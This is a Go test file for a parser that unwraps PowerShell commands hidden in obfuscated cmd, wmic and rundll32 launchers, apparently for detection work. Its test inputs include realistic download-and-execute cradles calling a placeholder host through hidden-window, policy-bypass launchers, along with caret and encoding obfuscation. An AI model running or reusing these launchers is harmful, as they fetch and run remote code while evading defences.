package launch

import (
	"encoding/base64"
	"runtime/debug"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

type wantCase struct{ in, kind, inner string }

func checkUnwrap(t *testing.T, cases []wantCase) {
	t.Helper()
	for _, c := range cases {
		inner, kind, ok := Unwrap(c.in)
		if !ok || kind != c.kind || inner != c.inner {
			t.Errorf("Unwrap(%q)\n got %q %q %v\nwant %q %q", c.in, kind, inner, ok, c.kind, c.inner)
		}
	}
}

func checkNot(t *testing.T, ins ...string) {
	t.Helper()
	for _, in := range ins {
		if inner, kind, ok := Unwrap(in); ok || inner != "" || kind != "" {
			t.Errorf("Unwrap(%q) = %q %q %v, want no launcher", in, inner, kind, ok)
		}
	}
}

// The first sample of each bench/data/launcher-*.jsonl.gz.
func TestUnwrapSamples(t *testing.T) {
	const want = `IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')`
	for _, s := range []struct{ kind, in string }{
		{"ps", `POweRSHeLl  -nOPRof  -WINDowsT hIdde  -Ep  BypasS  -CO    "IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')"`},
		{"cmd", `cMD.exE   /CPOWerSHell -WIndOws HIDDEn  -NOPROfil -eXec ByPaSS -COmM   "IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')"`},
		{"wmic", `C:\WINDOws\sYStEm32\WBEM\wmiC  "PROCESS"   'caLL'    CrEAte "POWERSHEll -NOpROfiLe -EX  BYpasS  -wINDOWs hIDdEN -coMmAn   IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')"`},
		{"rundll", `c:\winDOwS\sYstEm32\RUNDLL32 SHELL32.DLL,ShellExec_RunDLL  "PowErSHElL"   "  -eXecUtIOnP  BypaSS" "-nOp "   "-wiNdowST hIdDen "   "  -c "  "IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')"`},
		{"var", "c:\\WINDOWS\\SYsTEM32\\CmD.exE  /C  \"SEt  wpgR=IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')&&   poweRshElL -EXecUTiOnpO BYpASS -wiNdoWstY hi -Nop  -cOmMa    ${ExecUTIoNcoNTExT}.\\\"I`NVokecom`mA`Nd\\\".(  \\\"{2}{0}{1}{3}\\\" -f'NVok','es','i','cRIPt').Invoke(  (.(  'Ls'  ) (\\\"{0}{1}{2}\\\" -f'eNv',':wp','gR' )  ).\\\"v`Alue\\\" )\""},
		{"stdin", `Cmd.exE  /c  " ECHo IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')  |  PowersHELl -eXEcUti  bYpASS  -WiNd  Hid  -noPRofiL -c  $exECutioNcoNTexT.InVoKeCoMManD.INvoKEscrIPT(${iNPUt}  )"`},
	} {
		checkUnwrap(t, []wantCase{{s.in, s.kind, want}})
	}
}

func enc(s string) string {
	var raw []byte
	for _, u := range utf16.Encode([]rune(s)) {
		raw = append(raw, byte(u), byte(u>>8))
	}
	return base64.StdEncoding.EncodeToString(raw)
}

func TestUnwrapPowerShell(t *testing.T) {
	checkUnwrap(t, []wantCase{
		{`powershell -c Get-Process`, "ps", `Get-Process`},
		{`powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "Get-Service | Out-File C:\s.txt"`, "ps", `Get-Service | Out-File C:\s.txt`},
		{`"C:\Program Files\PowerShell\7\pwsh.exe" -NoLogo -c "Get-Date"`, "ps", `Get-Date`},
		{`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe /nop /w hidden /c "gci env:"`, "ps", `gci env:`},
		{"powershell \u2013nop \u2014w 1 \u2015c Get-Date", "ps", `Get-Date`},
		{`pwsh -wd C:\x -settings a.json -cus pipe -c Get-Date`, "ps", `Get-Date`},
		{`powershell -Version 2 -InputFormat None -OutputFormat Text -PSConsoleFile a -ConfigurationName b -Sta -c Get-Date`, "ps", `Get-Date`},
		// Arguments are split as the C runtime does and joined with one space.
		{`powershell -c Write-Host    "a   b"   c`, "ps", `Write-Host a   b c`},
		{`powershell -c "Write-Host \"a b\""`, "ps", `Write-Host "a b"`},
		{`powershell -c "Write-Host ""a b"""`, "ps", `Write-Host "a b"`},
		{`powershell -c "dir C:\\" \\srv\x \\\"q`, "ps", `dir C:\ \\srv\x \"q`},
		{"powershell -c \"Get-Date\nGet-Host\"", "ps", "Get-Date\nGet-Host"},
		{`powershell -c "iex 'x`, "ps", `iex 'x`}, // cut off
		// What stands alone is a command too, for powershell.exe.
		{`powershell "iex (gc a.txt -raw)"`, "ps", `iex (gc a.txt -raw)`},
		{`powershell -nop iex $x`, "ps", `iex $x`},
		{`powershell -w hidden Get-Process -Name x`, "ps", `Get-Process -Name x`},
		{`powershell & {Get-Date}`, "ps", `& {Get-Date}`},
		// Carets show that cmd reads the line.
		{`p^ow^ershell -^c "Get-Date" ^| Out-Host`, "ps", `Get-Date | Out-Host`},
		{`powershell -c powershell -c Get-Date`, "ps", `powershell -c Get-Date`},
	})
	b := enc("Get-Date")
	for _, in := range []string{
		`powershell -enc ` + b, `powershell -e ` + b, `powershell -ec ` + b, `powershell -en "` + b + `"`,
		`powershell.exe -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand ` + b + ` -nologo`, `pwsh /encod ` + b,
		`powershell -EncodedArguments ` + b + ` -enc ` + b,
	} {
		checkUnwrap(t, []wantCase{{in, "ps", "-enc " + b}})
	}
	checkUnwrap(t, []wantCase{{`%COMSPEC% /b /c start /b /min powershell.exe -nop -w hidden -enc ` + b, "cmd", "-enc " + b}})
}

func TestUnwrapCmd(t *testing.T) {
	checkUnwrap(t, []wantCase{
		{`cmd /c powershell -c Get-Date`, "cmd", `Get-Date`},
		{`cmd.exe /s /c "powershell -c "Get-Date; Get-Host""`, "cmd", `Get-Date; Get-Host`},
		{`cmd /d /q/v:on/c"powershell -c Get-Date"`, "cmd", `Get-Date`},
		{`"C:\Windows\System32\cmd.exe" /k powershell -c Get-Date`, "cmd", `Get-Date`},
		{`cmd /c "C:\Program Files\PowerShell\7\pwsh.exe" -c Get-Date`, "cmd", `Get-Date`},
		{`c^md /c po^wer^shell -c Get-^Date`, "cmd", `Get-Date`},
		{`cmd /c "p^owershell -c "a^b" c^&d"`, "cmd", `a^b c&d`}, // carets stay inside quotes
		{`cmd /c "powershell -c iwr %TEMP%\a -O %x%"`, "cmd", `iwr %TEMP%\a -O %x%`},
		// The part that starts PowerShell is what counts.
		{`cmd /c "cd C:\x && powershell -c Get-Date & del a.txt"`, "cmd", `Get-Date`},
		{`cmd /c ping -n 5 192.0.2.1 >nul 2>&1 & powershell -c Get-Date >out.txt 2>&1`, "cmd", `Get-Date`},
		{`cmd /c "(powershell -c Get-Date) || exit"`, "cmd", `Get-Date`},
		{`cmd /c start "" /d C:\x /min powershell -c Get-Date`, "cmd", `Get-Date`},
		{`cmd /c start /min "" powershell -c Get-Date`, "cmd", `Get-Date`},
		{`cmd /c start /b "" powershell -c Get-Date`, "cmd", `Get-Date`},
		{`cmd /c start /d "C:\a b" /min "a title" /b "powershell" -c Get-Date`, "cmd", `Get-Date`},
		{`cmd /c "@call powershell -c Get-Date"`, "cmd", `Get-Date`},
		{`cmd /c cmd /c powershell -c Get-Date`, "cmd", `Get-Date`},
		// Two of them run one after the other.
		{`cmd /c "powershell -c Get-Date & powershell -c Get-Host"`, "cmd", "Get-Date\nGet-Host"},
	})
	checkNot(t, `cmd /c dir`, `cmd /c "echo powershell -c Get-Date"`, `cmd /c echo powershell -c Get-Date > a.bat`,
		`cmd powershell -c Get-Date`, `cmd`, `cmd /c`, `cmd /c "rem & powershell -c Get-Date"`,
		`cmd /c "echo a^&powershell -c Get-Date"`, `cmd /c "findstr "a & powershell -c Get-Date""`)
}

func TestUnwrapVar(t *testing.T) {
	checkUnwrap(t, []wantCase{
		{`cmd /c "set x=Get-Date&& powershell iex $env:x"`, "var", `Get-Date`},
		{`cmd /c "set x=Write-Host 'a & b'^&^& 1 && powershell -c "$env:X | iex""`, "var", `Write-Host 'a`},
		{`cmd /c "set "x=Get-Date"&&powershell -c iex (gi env:x).value"`, "var", `Get-Date`},
		{`cmd /c "set x=Get-Date&& powershell -c iex ([Environment]::GetEnvironmentVariable('X','Process'))"`, "var", `Get-Date`},
		{`cmd /c "set a=Get-&&set b=Date&&powershell iex ($env:a+$env:b)"`, "var", `Get-Date`},
		{`cmd /c "set a=Write-Host &&set b=hi&&powershell iex ($env:a+$env:b)"`, "var", `Write-Host hi`},
		{`cmd /c "set x=Get-Date&& cmd /c powershell iex $env:x"`, "var", `Get-Date`},
		// cmd puts the text in itself.
		{`cmd /c "set x=Get-Date&& call powershell -c %x%"`, "cmd", `Get-Date`},
		{`cmd /c "set x=powershell -c Get-Date&& call %X%"`, "cmd", `Get-Date`},
		{`cmd /v:on /c "set x=Get-Date&& powershell -c !x!"`, "cmd", `Get-Date`},
		{`cmd /c "set x=Get-Date&& powershell -c 'a!x!'"`, "cmd", `'a!x!'`},
		// PowerShell does not run the variable, or not for certain.
		{`cmd /c "set x=1&& powershell -c Get-Date"`, "cmd", `Get-Date`},
		{`cmd /c "set x=http://example.com/&& powershell -c iwr $env:x"`, "cmd", `iwr $env:x`},
		{`cmd /c "set x=a&& powershell -c iex $env:y"`, "cmd", `iex $env:y`},
		{`cmd /c "set x=a&& powershell -c foo; iex $env:x"`, "cmd", `foo; iex $env:x`},
		{`cmd /c "set x=a| powershell -c iex $env:x"`, "cmd", `iex $env:x`}, // set in another process
		{`cmd /c "set x=a&& set x=&& powershell -c iex $env:x"`, "cmd", `iex $env:x`},
		{`cmd /c "set /a x=1+1&& powershell -c iex $env:x"`, "cmd", `iex $env:x`},
	})
}

func TestUnwrapStdin(t *testing.T) {
	checkUnwrap(t, []wantCase{
		{`cmd /c "echo Get-Date | powershell -"`, "stdin", `Get-Date`},
		{`cmd /c echo Get-Date | powershell -nop -c -`, "stdin", `Get-Date`},
		{`cmd /c "echo Get-Date|powershell"`, "stdin", `Get-Date`},
		{`cmd /c "echo Get-Date|pwsh -f -"`, "stdin", `Get-Date`},
		{`cmd /c "echo iex 'a' ^| b ^& c | powershell -c $input ^| iex"`, "stdin", `iex 'a' | b & c`},
		{`cmd /c "echo/Get-Date | powershell iex $input"`, "stdin", `Get-Date`},
		{`cmd /c "(echo Get-Date& echo Get-Host) | powershell -"`, "stdin", "Get-Date\nGet-Host"},
		{`cmd /c "set x=Get-Date&& cmd /c echo %x% ^| powershell -"`, "stdin", `Get-Date`},
		{`cmd /c "echo powershell -c Get-Date | cmd"`, "cmd", `Get-Date`},
		{`cmd /c "(echo cd x& echo powershell -c Get-Date) | cmd"`, "cmd", `Get-Date`},
		// Not known to run its input.
		{`cmd /c "echo a | powershell -c $input.Length"`, "cmd", `$input.Length`},
		{`cmd /c "echo a | powershell -c Get-Date"`, "cmd", `Get-Date`},
		{`cmd /c "(echo a& echo b) | powershell -c iex $input"`, "cmd", `iex $input`}, // it reads "a b"
		{`cmd /c "type a.txt | powershell -c iex $input"`, "cmd", `iex $input`},
	})
	checkNot(t, `cmd /c "type a.txt | powershell -"`, `cmd /c "echo a | findstr a | powershell -"`,
		`cmd /c "echo a & powershell -"`, `cmd /c "(echo a& type b) | powershell -"`, `powershell -`)
}

func TestUnwrapWmicRundll(t *testing.T) {
	checkUnwrap(t, []wantCase{
		{`wmic process call create "powershell -c Get-Date"`, "wmic", `Get-Date`},
		{`wmic /node:"h 1" /user:u process call create 'powershell -c "Get-Date"'`, "wmic", `Get-Date`},
		{`wmic path win32_process call create "cmd /c powershell -c Get-Date", "C:\"`, "wmic", `Get-Date`},
		{`wmic process call create "\"C:\a b\powershell.exe\" -c \"Get-Date\""`, "wmic", `Get-Date`},
		{`wmic process call create "powershell -c Write-Host "\"a b"\" c"`, "wmic", `Write-Host "a b" c`},
		{`wmic /node:10.0.0.5 process call create "cmd.exe /c powershell -nop -c \"IEX ('Write-'+'Host hi')\""`, "wmic", `IEX ('Write-'+'Host hi')`},
		{`wmic process call create "powershell -w hidden -c \"Write-Host 'a  b'\" 1", "C:\"`, "wmic", `Write-Host 'a  b' 1`},
		{`rundll32 shell32,ShellExec_RunDLLA powershell -c Get-Date`, "rundll", `Get-Date`},
		{`rundll32.exe C:\Windows\System32\shell32.dll,ShellExec_RunDLL "cmd.exe" /c "powershell -c Get-Date"`, "rundll", `Get-Date`},
	})
	checkNot(t, `wmic process list brief`, `wmic process where name="powershell.exe" get commandline`,
		`wmic process call create "calc.exe"`, `wmic process call terminate "powershell -c a"`,
		`rundll32 shell32.dll,Control_RunDLL powershell -c Get-Date`, `rundll32 a.dll,ShellExec_RunDLL powershell -c Get-Date`,
		`rundll32 powershell -c Get-Date`)
}

// Words around the name of a command do not make a sentence a script, and a
// script does not become a sentence for its words.
func TestUnwrapProse(t *testing.T) {
	checkNot(t, `PowerShell Get-ChildItem cmdlet`, `PowerShell Get-ChildItem and Get-Item are cmdlets`, `PowerShell gci is an alias`,
		`PowerShell cmdlet(s) are installed`, `PowerShell Get-ChildItem's parameters are listed below`, `PowerShell type(s) supported`, `PowerShell Invoke-WebRequest(IWR) downloads a file`,
		`PowerShell IEX(alias) runs a string`, `PowerShell Get-ChildItem() is not how you call it`,
		`powershell Get-Process returns every process on the machine`,
		`PowerShell uses $env:PATH to look up programs`, `PowerShell 5.1 and Invoke-WebRequest are installed`,
		`PowerShell -Command lets you run a script`, `PowerShell -Command runs the text that you give it.`,
		`PowerShell scripts can call [Environment]::GetEnvironmentVariable('x') to read values`,
		`PowerShell for Windows`, `PowerShell (New-Object) creates objects`, `powershell.exe (PID 1234) started C:\Windows\System32\cmd.exe`,
		`PowerShell .NET classes`, `powershell.exe 1234 C:\Windows\powershell.exe -enc `+enc("Get-Date"),
		`wmic process call create "powershell -c Get-Date" is a known technique`,
		`wmic process call create "powershell ..." is a known technique`)
	for _, code := range []string{
		`Write-Host this is the end`, `echo and that is all you get`, `Get-Command cmd`, `$a = 1; $a`, `(gc a.txt) -join ''`, `(1..3)|%{$_}`,
		`[Convert]::ToInt32(1)`, `.\a.ps1 is it`, `. .\a.ps1`, `&('i'+'ex') 1`, `.( 'i'+'ex') 1`, `if ($x) {1}`, `foreach($i in 1){$i}`,
		`sleep 5; iex $x`, `foo; iex $x`, `foo;iex('a')`,
		`IEX(New-Object Net.WebClient).DownloadString('http://example.com/h1')`, `iex('Write-'+'Host h2')`, `IEX(IWR('http://example.com/h4'))`,
		`Invoke-Expression(New-Object Net.WebClient).DownloadString('http://example.com/h6')`, "I`E`X('Write-'+'Host h9')", `iex(Get-Clipboard)`, `iex(gcb)`,
		`iex$x`, `gc'a.txt'`, `sleep(5)`, `i''ex 'a'`, "i`ex $x", "I`Nvoke-ExpressIon 1", `1..3 | % {$_}`, `C:\x\a.exe is`, `-join $x`,
	} {
		if !strings.HasPrefix(code, "-") {
			checkUnwrap(t, []wantCase{{`powershell -nop ` + code, "ps", code}})
		}
		checkUnwrap(t, []wantCase{{`powershell -c ` + code, "ps", code}})
	}
	// Any words may be a command behind -Command, and all that is quoted is one.
	for _, code := range []string{`whoami`, `net user a b`, `ping example.com`, `runas /user:a b`} {
		checkUnwrap(t, []wantCase{{`powershell -c ` + code, "ps", code}})
	}
	checkUnwrap(t, []wantCase{
		{`powershell -c "lets you run a script"`, "ps", `lets you run a script`},
		{`powershell "lets you run a script"`, "ps", `lets you run a script`},
		{`wmic process call create "powershell -c Get-Date" > nul`, "wmic", `Get-Date`},
	})
}

func TestUnwrapNotALauncher(t *testing.T) {
	checkNot(t, `Get-Process`, ``, `   `, `"`, `^`, `powershell`, `powershell.exe -NoExit`,
		// Nothing to show: a script file, a switch PowerShell does not know, a missing value.
		`powershell -ExecutionPolicy RemoteSigned -File run.ps1`, `powershell -f a.ps1 -c b`, `pwsh a.ps1`, `powershell -help`,
		`powershell -foo Get-Date`, `powershell -no Get-Date`, `powershell -c`, `powershell -w`, `powershell -enc`,
		`powershell -enc @@@@`, `powershell -enc blah`, `powershell -enc argument`,
		// Other commands that mention one.
		`Start-Process powershell -ArgumentList '-c Get-Date'`, `$p = "powershell -c Get-Date"`, `& powershell -c Get-Date`,
		`"powershell -c Get-Date"`, `'powershell' -c Get-Date`, `schtasks /create /tn a /tr "powershell -c Get-Date"`,
		`Get-Process powershell | Stop-Process`, `powershell_ise -c Get-Date`, `mypowershell -c Get-Date`,
		`https://example.com/powershell -c Get-Date`, `powershell.txt -c Get-Date`,
		// Prose.
		`PowerShell is a shell`, `PowerShell 7.4 was released`, `powershell.exe was started by explorer.exe`,
		`PowerShell (pwsh) is cross-platform`, `PowerShell -Command is the parameter that takes a command`,
		`powershell -version is old`, `cmd /c powershell is a common sight; look for it`, `powershell, cmd and wmic`,
		`powershell -enc is short for -EncodedCommand`,
		// Log lines with something in front.
		`2026-01-02 10:00:00 powershell -c Get-Date`, `ParentImage: C:\Windows\powershell.exe`,
		// Scripts of several lines.
		"powershell -c Get-Date\nGet-Process", "cmd /c \"powershell -c a\"\r\nexit", "cmd /c powershell -c \"a\"\nif ($x) {\n \"b\"\n}",
	)
}

var hostile = []string{
	`"`, `^`, `\`, `&`, `|`, `(`, `)`, `%`, `!`, `%x%`, `!x!`, `>`, `x 1>a `, `\"`, `""`, `" `, `a `, `@`, `-c `, `call `, `start `, `/c `, `,`,
	`cmd /c `, `echo a|`, `echo a&`, `set x=a&`, `set x=%x%%x%&`, `call set x=%x%%x%&`, `(echo a&`, `powershell iex $env:x&`, `powershell -c a&`, `$env:x;`,
	`'a'+`, `-nop `, `/node:a `, `iex $input;`, "\n", `echo a >a `, "set x=a&powershell iex $env:x&",
	`if a==b `, `if a==b (`, `if 1 equ 2 echo a&`, `if a==b (set x=a) else `, `for %i in (a) do `, `for %i in (a) do set x=b&`, `for a `,
	`(for %i in (a) do set y=a)&`, `%x:a=b%`, `!x:~1,2!`, `%x:~`, `set x=%x:a=aa%&`, `set x=%x:~1%b&`, `call set y=%x:*a=b%&`, `endlocal&`,
	`set /a x=1,`, `set y=%os%&`, `=&`, `a && `, `a & "`, `& cmd`, `'`, `^a`, `a;`, `is `, `(((`, `. `, `the a `,
}

func TestUnwrapHostile(t *testing.T) {
	// The race detector makes regular expressions some thirty times slower.
	size, limit := 1<<20, 5*time.Second
	if bi, ok := debug.ReadBuildInfo(); ok && slices.Contains(bi.Settings, debug.BuildSetting{Key: "-race", Value: "true"}) {
		size, limit = size/16, limit*2
	}
	var worst time.Duration
	check := func(in string) {
		t.Helper()
		start := time.Now()
		inner, _, ok := Unwrap(in)
		d := time.Since(start)
		worst = max(worst, d)
		if d > limit { // it takes well under one
			t.Errorf("%.40q…: %v", in, d)
		}
		if len(inner) > len(in) || ok != (inner != "") {
			t.Errorf("%.40q…: ok %v with %d bytes", in, ok, len(inner))
		}
	}
	for _, head := range []string{
		``, `powershell `, `powershell -c `, `p^owershell -c `, `cmd `, `cmd /c `, `cmd /c "`, `cmd /v /c set x=aaaaaaaa&`,
		`cmd /c set x=a&powershell -c iex $env:x;`, `cmd /v /c set x=aaaaaaaa&for %i in (a) do `, `cmd /c echo a|powershell -c `, `wmic `, `wmic process call create `,
		`wmic process call create "powershell -c `, `rundll32 `, `rundll32 shell32,ShellExec_RunDLL powershell `,
	} {
		for _, h := range hostile {
			check(head + strings.Repeat(h, size/64/len(h)))
		}
	}
	for _, h := range []string{"a;", "a; ", "a b;", "'a"} {
		check(`cmd /c ` + strings.Repeat(`powershell `+strings.Repeat(h, 4096/len(h))+`&`, size/4096))
	}
	for _, h := range hostile {
		check(`echo a&` + strings.Repeat(h, size/len(h)))
		check(`powershell ` + strings.Repeat(h, size/len(h)))
		check(`cmd /c ` + strings.Repeat(h, size/len(h)))
	}
	// Every reference to a large value, and every reader of a large pipe.
	for _, h := range []string{"a", "é"} {
		value := strings.Repeat(h, size/2/len(h))
		for _, of := range []string{`%a%`, `%a:~1,1%`, `%a:~-1%`, `%a:~1%`, `%a:~1,-1%`, `%a:b=c%`, `%a:a=%`, `%a:*a=b%`} {
			check(`set a=` + value + `& powershell -c Get-Date& powershell -c ` + strings.Repeat(of, size/2/len(of)))
			check(`set a=` + value + `& powershell -c Get-Date` + strings.Repeat(`& powershell -c `+of, size/32/len(of)))
		}
		for _, reader := range []string{`powershell -`, `cmd`, `powershell iex $input`} {
			check(`echo ` + value + `|(powershell -c Get-Date` + strings.Repeat(`& `+reader, size/2/(2+len(reader))) + `)`)
		}
	}
	t.Logf("worst %v", worst)
}

func FuzzUnwrap(f *testing.F) {
	for _, s := range []string{
		`cmd /v:on /c "set x=iex 'a'&& (echo !x!%x%& echo b^|c) | powershell -c $input ^| iex 2>nul"`,
		`wmic /node:h process call create "\"powershell\" -c \"a\"", "C:\"`,
		`rundll32 SHELL32.DLL,, ShellExec_RunDLL "powershell" " -w 1 " "-c" "iex \"a\""`,
		`cmd /v /c "set x=ab&& for /l %i in (1,-1,0) do set y=!y!!x:~%i,1!& if /i not a == b (call set x=%x:*a=c%) else powershell iex $env:x"`,
		`cmd /c "set x=a&&powershell -nop -c iex (gi env:x).value"`,
		`p^owershell -enc ` + enc("Get-Date"), `%comspec% /c start "" /d x powershell iex $x`,
	} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		inner, kind, ok := Unwrap(s)
		if ok != (strings.TrimSpace(inner) != "") || ok != (kind != "") {
			t.Errorf("Unwrap(%q) = %q %q %v", s, inner, kind, ok)
		}
		if len(inner) > len(s) {
			t.Errorf("Unwrap(%q) is longer than its input: %q", s, inner)
		}
	})
}
